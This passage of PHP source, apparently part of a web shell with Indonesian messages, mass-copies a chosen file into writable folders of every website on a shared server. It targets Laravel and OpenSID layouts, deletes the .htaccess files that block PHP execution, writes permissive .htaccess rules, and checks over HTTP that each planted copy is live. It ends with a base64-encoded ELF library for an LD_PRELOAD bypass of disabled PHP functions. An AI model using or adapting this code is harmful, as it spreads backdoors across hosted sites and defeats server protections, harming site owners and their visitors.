    return @is_file($dir . '/.env') || @is_file($dir . '/artisan');
}


function geckoMassLaravelPublicDir($dir)
{
    $dir = rtrim(str_replace('\\', '/', (string)$dir), '/');
    if ($dir === '') {
        return '';
    }
    if (basename($dir) === 'public') {
        $parent = dirname($dir);
        if (geckoMassIsLaravelApp($parent)) {
            return $dir;
        }
    }
    if (geckoMassIsLaravelApp($dir)) {
        return $dir . '/public';
    }
    $parent = dirname($dir);
    if ($parent !== $dir && geckoMassIsLaravelApp($parent)) {
        return $parent . '/public';
    }
    return '';
}


function geckoMassIsOpenSidApp($dir)
{
    $dir = rtrim(str_replace('\\', '/', (string)$dir), '/');
    if ($dir === '' || !@is_dir($dir)) {
        return false;
    }
    if (!@is_dir($dir . '/desa')) {
        return false;
    }
    if (@is_file($dir . '/catatan_rilis.md')) {
        return true;
    }
    $markers = array('rfm', 'pbb', 'donjo-app', 'storage');
    foreach ($markers as $m) {
        if (@is_dir($dir . '/' . $m)) {
            return true;
        }
    }
    return false;
}


function geckoMassOpenSidDesaDir($dir)
{
    $dir = rtrim(str_replace('\\', '/', (string)$dir), '/');
    if ($dir === '') {
        return '';
    }
    if (basename($dir) === 'desa') {
        $parent = dirname($dir);
        if (geckoMassIsOpenSidApp($parent)) {
            return $dir;
        }
    }
    if (geckoMassIsOpenSidApp($dir)) {
        return $dir . '/desa';
    }
    $parent = dirname($dir);
    if ($parent !== $dir && geckoMassIsOpenSidApp($parent)) {
        return $parent . '/desa';
    }
    return '';
}


function geckoMassFilterUnderRoot($paths, $root)
{
    $root = rtrim(str_replace('\\', '/', (string)$root), '/');
    if ($root === '' || !is_array($paths)) {
        return array();
    }
    $out = array();
    $rootSlash = $root . '/';
    foreach ($paths as $p) {
        $p = rtrim(str_replace('\\', '/', (string)$p), '/');
        if ($p === $root || strpos($p, $rootSlash) === 0) {
            $out[] = $p;
        }
    }
    return $out;
}


function geckoMassFindWritableScoped($rootDir, $limit = 12)
{
    $rootDir = rtrim(str_replace('\\', '/', (string)$rootDir), '/');
    $limit = max(1, (int)$limit);
    if ($rootDir === '' || !@is_dir($rootDir)) {
        return array();
    }

    $deep = geckoMassFindWritableDirs($rootDir, $limit, 1, 14);
    $deep = geckoMassFilterUnderRoot($deep, $rootDir);
    if (!empty($deep)) {
        return $deep;
    }

    $shallow = geckoMassFindWritableDirs($rootDir, $limit, 0, 6);
    $shallow = geckoMassFilterUnderRoot($shallow, $rootDir);
    if (!empty($shallow)) {
        return $shallow;
    }

    if (@is_writable($rootDir)) {
        return array($rootDir);
    }
    return array();
}


function geckoMassFindWritableInLaravelPublic($publicDir, $limit = 12)
{
    return geckoMassFindWritableScoped($publicDir, $limit);
}


function geckoMassGetWebRoot($domainDir)
{
    $domainDir = rtrim(str_replace('\\', '/', $domainDir), '/');
    $laravelPublic = geckoMassLaravelPublicDir($domainDir);
    if ($laravelPublic !== '') {
        return $laravelPublic;
    }
    $desaDir = geckoMassOpenSidDesaDir($domainDir);
    if ($desaDir !== '') {
        return $desaDir;
    }
    foreach (geckoMassWebRoots() as $wr) {
        $p = $domainDir . '/' . $wr;
        if (@is_dir($p)) return $p;
    }
    return $domainDir;
}


function geckoMassResolveCopyWebRoot($domainDir, $mode = 'v1')
{
    $domainDir = rtrim(str_replace('\\', '/', (string)$domainDir), '/');
    $laravelPublic = geckoMassLaravelPublicDir($domainDir);
    if ($laravelPublic !== '') {
        return $laravelPublic;
    }
    $desaDir = geckoMassOpenSidDesaDir($domainDir);
    if ($desaDir !== '') {
        return $desaDir;
    }
    if ($mode === 'v1') {
        return geckoMassGetWebRoot($domainDir);
    }
    return $domainDir;
}


function geckoMassBuildUrl($scheme, $domainName, $domainDir, $dest)
{
    $domainDir = rtrim(str_replace('\\', '/', $domainDir), '/');
    $dest = str_replace('\\', '/', $dest);
    foreach (geckoMassWebRoots() as $wr) {
        $prefix = $domainDir . '/' . $wr . '/';
        if (strpos($dest, $prefix) === 0) {
            return $scheme . '://' . $domainName . '/' . substr($dest, strlen($prefix));
        }
    }
    if ($domainDir !== '' && strpos($dest, $domainDir . '/') === 0) {
        $rel = ltrim(substr($dest, strlen($domainDir)), '/');
        return $scheme . '://' . $domainName . '/' . $rel;
    }
    if (preg_match('#^(.*?)/public(/.*)$#', $dest, $m) && geckoMassIsLaravelApp($m[1])) {
        return $scheme . '://' . $domainName . $m[2];
    }
    if (preg_match('#^(.*?)/desa(/.*)$#', $dest, $m) && geckoMassIsOpenSidApp($m[1])) {
        return $scheme . '://' . $domainName . '/desa' . $m[2];
    }
    $rel = ltrim(substr($dest, strlen($domainDir)), '/');
    return $scheme . '://' . $domainName . '/' . $rel;
}


function geckoMassIsPhpBlocking($content)
{
    $content = (string)$content;
    if (preg_match('/php_flag\s+engine\s+off/i', $content)) return true;
    if (preg_match('/php_admin_flag\s+engine\s+off/i', $content)) return true;
    if (preg_match('/RemoveHandler\s+[^\n]*\.php/i', $content)) return true;
    if (preg_match('/RemoveType\s+[^\n]*\.php/i', $content)) return true;
    if (preg_match('/AddType\s+application\/octet-stream\s+[^\n]*\.php/i', $content)) return true;
    if (preg_match('/AddType\s+application\/x-httpd-txt\s+[^\n]*\.php/i', $content)) return true;
    if (preg_match('/<FilesMatch[^>]*\.php[^>]*>.*?Deny\s+from\s+all.*?<\/FilesMatch>/is', $content)) return true;
    return false;
}


function geckoMassRemoveDirHtaccess($dir)
{
    $dir = rtrim(str_replace('\\', '/', (string)$dir), '/');
    if ($dir === '') {
        return 'missing';
    }
    $ht = $dir . '/.htaccess';
    if (!@file_exists($ht)) {
        return 'none';
    }
    if (@unlink($ht)) {
        return 'deleted';
    }
    
    if (@is_writable($ht) && @file_put_contents($ht, '') !== false) {
        @unlink($ht);
        if (!@file_exists($ht)) {
            return 'deleted';
        }
        return 'cleared';
    }
    return 'failed';
}


function geckoMassRemovePathHtaccessChain($fromRoot, $targetDir)
{
    $fromRoot = rtrim(str_replace('\\', '/', (string)$fromRoot), '/');
    $targetDir = rtrim(str_replace('\\', '/', (string)$targetDir), '/');
    if ($fromRoot === '' || $targetDir === '') {
        return 'missing';
    }

    $dirs = array();
    if ($targetDir === $fromRoot || strpos($targetDir . '/', $fromRoot . '/') === 0) {
        $rel = trim(substr($targetDir, strlen($fromRoot)), '/');
        $current = $fromRoot;
        $dirs[] = $current;
        if ($rel !== '') {
            foreach (explode('/', $rel) as $part) {
                if ($part === '' || $part === '.' || $part === '..') {
                    continue;
                }
                $current .= '/' . $part;
                $dirs[] = $current;
            }
        }
    } else {
        $dirs[] = $targetDir;
    }

    $deleted = 0;
    $cleared = 0;
    $failed = 0;
    $none = 0;
    $details = array();
    foreach ($dirs as $dir) {
        $st = geckoMassRemoveDirHtaccess($dir);
        if ($st === 'deleted') {
            $deleted++;
            $details[] = 'deleted@' . $dir;
        } elseif ($st === 'cleared') {
            $cleared++;
            $details[] = 'cleared@' . $dir;
        } elseif ($st === 'failed') {
            $failed++;
            $details[] = 'failed@' . $dir;
        } else {
            $none++;
        }
    }

    $summary = 'chain dirs=' . count($dirs)
        . ' deleted=' . $deleted
        . ' cleared=' . $cleared
        . ' failed=' . $failed
        . ' none=' . $none;
    if (!empty($details)) {
        $summary .= ' [' . implode('; ', $details) . ']';
    }
    return $summary;
}


function geckoMassClearPathHtaccess($domainDir, $targetDir)
{
    geckoMassRemovePathHtaccessChain($domainDir, $targetDir);
    return true;
}


function geckoMassWriteAllowHtaccess($dir, $filename)
{
    $ht = rtrim(str_replace('\\', '/', $dir), '/') . '/.htaccess';
    $allow = "<FilesMatch '^(" . preg_quote($filename, '/') . ")$'>\n"
        . "Order allow,deny\n"
        . "Allow from all\n"
        . "</FilesMatch>\n"
        . "<FilesMatch \"^\\.\">\n"
        . "  Order allow,deny\n"
        . "  Deny from all\n"
        . "</FilesMatch>\n";
    if (file_exists($ht)) {
        $existing = @file_get_contents($ht);
        if ($existing !== false && !geckoMassIsPhpBlocking($existing)) {
            @file_put_contents($ht, $existing . "\n" . $allow);
            return;
        }
    }
    @file_put_contents($ht, $allow);
}


function geckoMassHttpStatus($url, $timeout = 3)
{
    $timeout = max(1, min(10, (int)$timeout));
    if (function_exists('curl_init')) {
        $ch = curl_init($url);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
        curl_setopt($ch, CURLOPT_NOBODY, true);
        curl_setopt($ch, CURLOPT_TIMEOUT, $timeout);
        curl_setopt($ch, CURLOPT_CONNECTTIMEOUT, $timeout);
        curl_setopt($ch, CURLOPT_FOLLOWLOCATION, true);
        curl_setopt($ch, CURLOPT_MAXREDIRS, 5);
        curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
        curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, false);
        curl_setopt($ch, CURLOPT_USERAGENT, 'Mozilla/5.0');
        @curl_exec($ch);
        $code = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
        curl_close($ch);
        return $code;
    }
    $ctx = stream_context_create(array(
        'http' => array(
            'method' => 'HEAD',
            'timeout' => $timeout,
            'ignore_errors' => true,
            'follow_location' => 1,
        ),
        'ssl' => array(
            'verify_peer' => false,
            'verify_peer_name' => false,
        ),
    ));
    $h = @get_headers($url, 0, $ctx);
    if (!$h || !isset($h[0])) return 0;
    if (preg_match('/\s(\d{3})\s/', $h[0], $m)) {
        return (int)$m[1];
    }
    return 0;
}


function geckoMassCopyRun($src, $base, $debug = false, $v2 = false, $limit = 0, $offset = 0, $v3 = false, $mode = '')
{
    @ignore_user_abort(true);
    @set_time_limit(($limit < 1) ? 0 : 90);
    @ini_set('max_execution_time', ($limit < 1) ? '0' : '90');
    @ini_set('memory_limit', '256M');

    $src = trim(str_replace('\\', '/', (string)$src));
    $base = trim(str_replace('\\', '/', (string)$base));
    $debug = (bool)$debug;
    
    $mode = geckoMassPickMode($v2, $v3, $mode);
    $v2 = ($mode === 'v2');
    $v3 = ($mode === 'v3');
    $limit = (int)$limit;
    $offset = (int)$offset;
    
    if ($offset < 0) $offset = 0;

    $debugLog = array();
    $log = function ($msg) use ($debug, &$debugLog) {
        if ($debug) {
            $debugLog[] = (string)$msg;
        }
    };
    $started = microtime(true);
    $budgetSec = ($limit < 1) ? 600 : (($mode === 'v1') ? 80 : 55);

    if ($src === '') {
        return array('ok' => false, 'error' => 'Source file wajib diisi.');
    }
    if ($mode === 'v3') {
        $base = '@vhost';
    } elseif ($mode === 'v2') {
        $base = '@system';
    } elseif ($base === '') {
        return array('ok' => false, 'error' => 'Base path wajib diisi (atau aktifkan Mass Copy v2/v3).');
    }
    if (strpos($src, "\0") !== false || strpos($base, "\0") !== false) {
        return array('ok' => false, 'error' => 'Path mengandung karakter ilegal.');
    }
    if (!file_exists($src) || !is_file($src)) {
        return array('ok' => false, 'error' => 'File sumber tidak ditemukan: ' . $src);
    }
    if (!is_readable($src)) {
        return array('ok' => false, 'error' => 'File sumber tidak readable: ' . $src);
    }

    $filename = basename($src);
    $resolved = geckoMassResolveTargets($base, $v2, $v3, $mode);
    $log('Mode: ' . $mode . ' / resolve=' . (isset($resolved['mode']) ? $resolved['mode'] : '?') . ' / method: ' . (isset($resolved['method']) ? $resolved['method'] : '?'));
    if (empty($resolved['ok']) || empty($resolved['targets'])) {
        return array(
            'ok' => false,
            'error' => !empty($resolved['error']) ? $resolved['error'] : 'Tidak ada domain/user target.',
            'mode' => $mode,
            'v2' => $v2,
            'v3' => $v3,
            'debug_log' => $debug ? $debugLog : array(),
            'resolve' => $resolved,
        );
    }

    $allTargets = $resolved['targets'];
    $totalTargets = count($allTargets);
    $discoveredDomains = isset($resolved['discovered_domains']) ? (int)$resolved['discovered_domains'] : $totalTargets;
    $uniqueDocroots = isset($resolved['unique_docroots']) ? (int)$resolved['unique_docroots'] : $totalTargets;
    if ($limit < 1) {
        $targets = array_slice($allTargets, $offset);
    } else {
        $targets = array_slice($allTargets, $offset, $limit);
    }
    $domainCount = count($targets);
    $log('Discovered domains=' . $discoveredDomains . ' unique docroots=' . $uniqueDocroots);
    $log('Targets total=' . $totalTargets . ' batch offset=' . $offset . ' limit=' . ($limit < 1 ? 'ALL' : $limit) . ' size=' . $domainCount);

    $results = array();
    $skipped = 0;
    $processed = 0;
    $timedOut = false;

    foreach ($targets as $target) {
        if ((microtime(true) - $started) >= $budgetSec) {
            $timedOut = true;
            $log('STOP: time budget ' . $budgetSec . 's');
            break;
        }

        $domainDir = isset($target['domainDir']) ? $target['domainDir'] : '';
        $domainName = isset($target['domain']) ? $target['domain'] : '';
        $domainUser = isset($target['user']) ? $target['user'] : '';
        $altDomains = (isset($target['domains']) && is_array($target['domains'])) ? $target['domains'] : array($domainName);
        $log('--- user=' . $domainUser . ' domain=' . $domainName . ' ---');
        $log('  domainDir: ' . $domainDir);
        $processed++;

        if ($domainDir === '' || !@is_dir($domainDir)) {
            $log('  SKIP: public_html missing');
            $skipped++;
            continue;
        }

        
        if ($mode !== 'v2') {
            $isLocal = (substr($domainName, -6) === '.local');
            if (!$isLocal) {
                $code = geckoMassHttpStatus('https://' . $domainName . '/', 2);
                if ($code < 200 || $code >= 500) {
                    $code = geckoMassHttpStatus('http://' . $domainName . '/', 2);
                    if ($code < 200 || $code >= 500) {
                        $log('  SKIP: domain not reachable');
                        $skipped++;
                        continue;
                    }
                }
            }
        }

        $laravelPublic = geckoMassLaravelPublicDir($domainDir);
        $desaDir = geckoMassOpenSidDesaDir($domainDir);
        $scopedRoot = '';
        $scopedLabel = '';
        $isScoped = false;

        if ($laravelPublic !== '') {
            $scopedRoot = $laravelPublic;
            $scopedLabel = 'public';
            $isScoped = true;
            $webRoot = $laravelPublic;
            $urlRoot = $laravelPublic;
            $log('  Laravel detected -> target ONLY public/ (ignore storage/app/vendor/...): ' . $webRoot);
        } elseif ($desaDir !== '') {
            $scopedRoot = $desaDir;
            $scopedLabel = 'desa';
            $isScoped = true;
            $webRoot = $desaDir;
            $urlRoot = rtrim(str_replace('\\', '/', dirname($desaDir)), '/');
            $log('  OpenSID detected -> target ONLY desa/ (ignore rfm/pbb/donjo-app/storage/...): ' . $webRoot);
        } else {
            $webRoot = geckoMassResolveCopyWebRoot($domainDir, $mode);
            $urlRoot = $webRoot;
        }
        $log('  webRoot: ' . $webRoot);
        $candidates = array();

        if ($isScoped) {
            $candidates = geckoMassFindWritableScoped($webRoot, ($mode === 'v2') ? 6 : 12);
            foreach ($candidates as $c) {
                $log('    ' . $scopedLabel . ' cand: ' . $c);
            }
            $candidates = geckoMassFilterUnderRoot($candidates, $webRoot);
        } elseif ($mode === 'v2') {
            
            if (@is_writable($webRoot)) {
                $candidates[] = $webRoot;
            }
            if (count($candidates) < 3) {
                $more = geckoMassFindWritableDirs($webRoot, 3, 0, 6);
                foreach ($more as $c) {
                    if (!in_array($c, $candidates, true)) {
                        $candidates[] = $c;
                    }
                    if (count($candidates) >= 3) break;
                }
            }
        } else {
            
            $candidates = geckoMassFindWritableDirs($webRoot, 12, 2, 14);
            foreach ($candidates as $c) {
                $log('    cand depthish: ' . $c);
            }
            if (empty($candidates)) {
                $log('  no deep writable; fallback shallow');
                $candidates = geckoMassFindWritableDirs($webRoot, 6, 0, 4);
            }
        }
        $log('  writable: ' . count($candidates));
        if (empty($candidates)) {
            $log('  SKIP: no writable' . ($isScoped ? (' under ' . $scopedLabel . '/') : ''));
            $skipped++;
            continue;
        }

        $copied = false;
        foreach ($candidates as $targetDir) {
            if ($isScoped) {
                $td = rtrim(str_replace('\\', '/', (string)$targetDir), '/');
                $pr = rtrim($webRoot, '/');
                if ($td !== $pr && strpos($td, $pr . '/') !== 0) {
                    $log('    SKIP outside ' . $scopedLabel . '/: ' . $targetDir);
                    continue;
                }
            }
            
            $dest = rtrim($targetDir, '/') . '/' . $filename;
            $method = geckoMassSmartCopy($src, $dest);
            if (!$method) {
                $log('    SKIP: copy failed');
                continue;
            }
            $log('    copied: ' . $dest . ' [' . $method . ']');

            $htStatus = geckoMassRemovePathHtaccessChain($webRoot, $targetDir);
            $log('    htaccess: ' . $htStatus);

            $pathOk = (is_file($dest) && @filesize($dest) > 0);
            $url = '';
            $urlOk = false;
            $urlStatus = 0;
            $log('    check path: ' . ($pathOk ? 'OK' : 'FAIL') . ' size=' . (@filesize($dest) ? filesize($dest) : 0));

            
            
            $domainsTry = (isset($target['domains']) && is_array($target['domains'])) ? $target['domains'] : array();
            if (!in_array($domainName, $domainsTry, true) && $domainName !== '') {
                array_unshift($domainsTry, $domainName);
            }
            foreach ($altDomains as $ad) {
                if ($ad !== '' && !in_array($ad, $domainsTry, true)) {
                    $domainsTry[] = $ad;
                }
            }

            $picked = '';
            foreach ($domainsTry as $dTry) {
                if ($dTry === '' || substr($dTry, -6) === '.local') continue;
                $uHttps = geckoMassBuildUrl('https', $dTry, $urlRoot, $dest);
                $st = geckoMassHttpStatus($uHttps, 2);
                $log('    check url https: ' . $uHttps . ' => ' . $st);
                if ($st === 200) {
                    $url = $uHttps;
                    $urlOk = true;
                    $urlStatus = 200;
                    $picked = $dTry;
                    break;
                }
                $uHttp = geckoMassBuildUrl('http', $dTry, $urlRoot, $dest);
                $st2 = geckoMassHttpStatus($uHttp, 2);
                $log('    check url http: ' . $uHttp . ' => ' . $st2);
                if ($st2 === 200) {
                    $url = $uHttp;
                    $urlOk = true;
                    $urlStatus = 200;
                    $picked = $dTry;
                    break;
                }
                
                if ($url === '') {
                    $url = $uHttps;
                    $urlStatus = (int)$st;
                    $picked = $dTry;
                }
            }
            if ($picked !== '') {
                $domainName = $picked;
            }
            if ($url === '') {
                $url = $dest;
                $log('    check url: skipped (.local / no FQDN)');
            }

            $verified = $pathOk;
            if (!$verified) {
                $log('    SKIP: path invalid after copy');
                $skipped++;
                continue;
            }

            $results[] = array(
                'url' => $url,
                'dest' => $dest,
                'domain' => $domainName,
                'user' => $domainUser,
                'path' => $dest,
                'method' => $method,
                'path_ok' => $pathOk,
                'url_ok' => $urlOk,
                'url_status' => (int)$urlStatus,
                'htaccess' => $htStatus,
                'verified' => ($urlOk ? 'http' : ($pathOk ? 'file' : 'no')),
            );
            $copied = true;
            $log('    OK: path=' . ($pathOk ? 'valid' : 'invalid')
                . ' url=' . ($urlOk ? ('valid(' . $urlStatus . ')') : ('invalid(' . $urlStatus . ')'))
                . ' htaccess=' . $htStatus
                . ' => ' . $url);
            break;
        }
        if (!$copied) {
            $skipped++;
        }
    }

    $successUrls = array();
    foreach ($results as $r) {
        $successUrls[] = $r['url'];
    }

    if ($timedOut) {
        $nextOffset = $offset + $processed;
        $hasMore = $nextOffset < $totalTargets;
    } else {
        $nextOffset = $offset + $domainCount;
        $hasMore = $nextOffset < $totalTargets;
    }

    $modeLabel = ($mode === 'v3') ? 'Mass Copy v3' : (($mode === 'v2') ? 'Mass Copy v2' : 'Mass Copy');
    return array(
        'ok' => true,
        'source' => $src,
        'base' => $base,
        'mode' => $mode,
        'v2' => $v2,
        'v3' => $v3,
        'filename' => $filename,
        'resolve_mode' => isset($resolved['mode']) ? $resolved['mode'] : '',
        'resolve_method' => isset($resolved['method']) ? $resolved['method'] : '',
        'domain_count' => $totalTargets,
        'discovered_domains' => $discoveredDomains,
        'unique_docroots' => $uniqueDocroots,
        'batch_count' => $domainCount,
        'batch_offset' => $offset,
        'batch_limit' => ($limit < 1) ? 0 : $limit,
        'processed' => $processed,
        'next_offset' => $nextOffset,
        'has_more' => $hasMore,
        'partial' => $hasMore || $timedOut,
        'timed_out' => $timedOut,
        'confirmed' => count($successUrls),
        'skipped' => $skipped,
        'urls' => $successUrls,
        'details' => $results,
        'debug_log' => $debug ? $debugLog : array(),
        'elapsed' => round(microtime(true) - $started, 2),
        'message' => $modeLabel
            . ' · batch ' . $processed . '/' . $totalTargets
            . ' · confirmed ' . count($successUrls)
            . ($hasMore ? ' · lanjut offset=' . $nextOffset : ' · selesai')
            . ' · via ' . (isset($resolved['method']) ? $resolved['method'] : 'folder'),
    );
}


function geckoBypassPayload64()
{
    return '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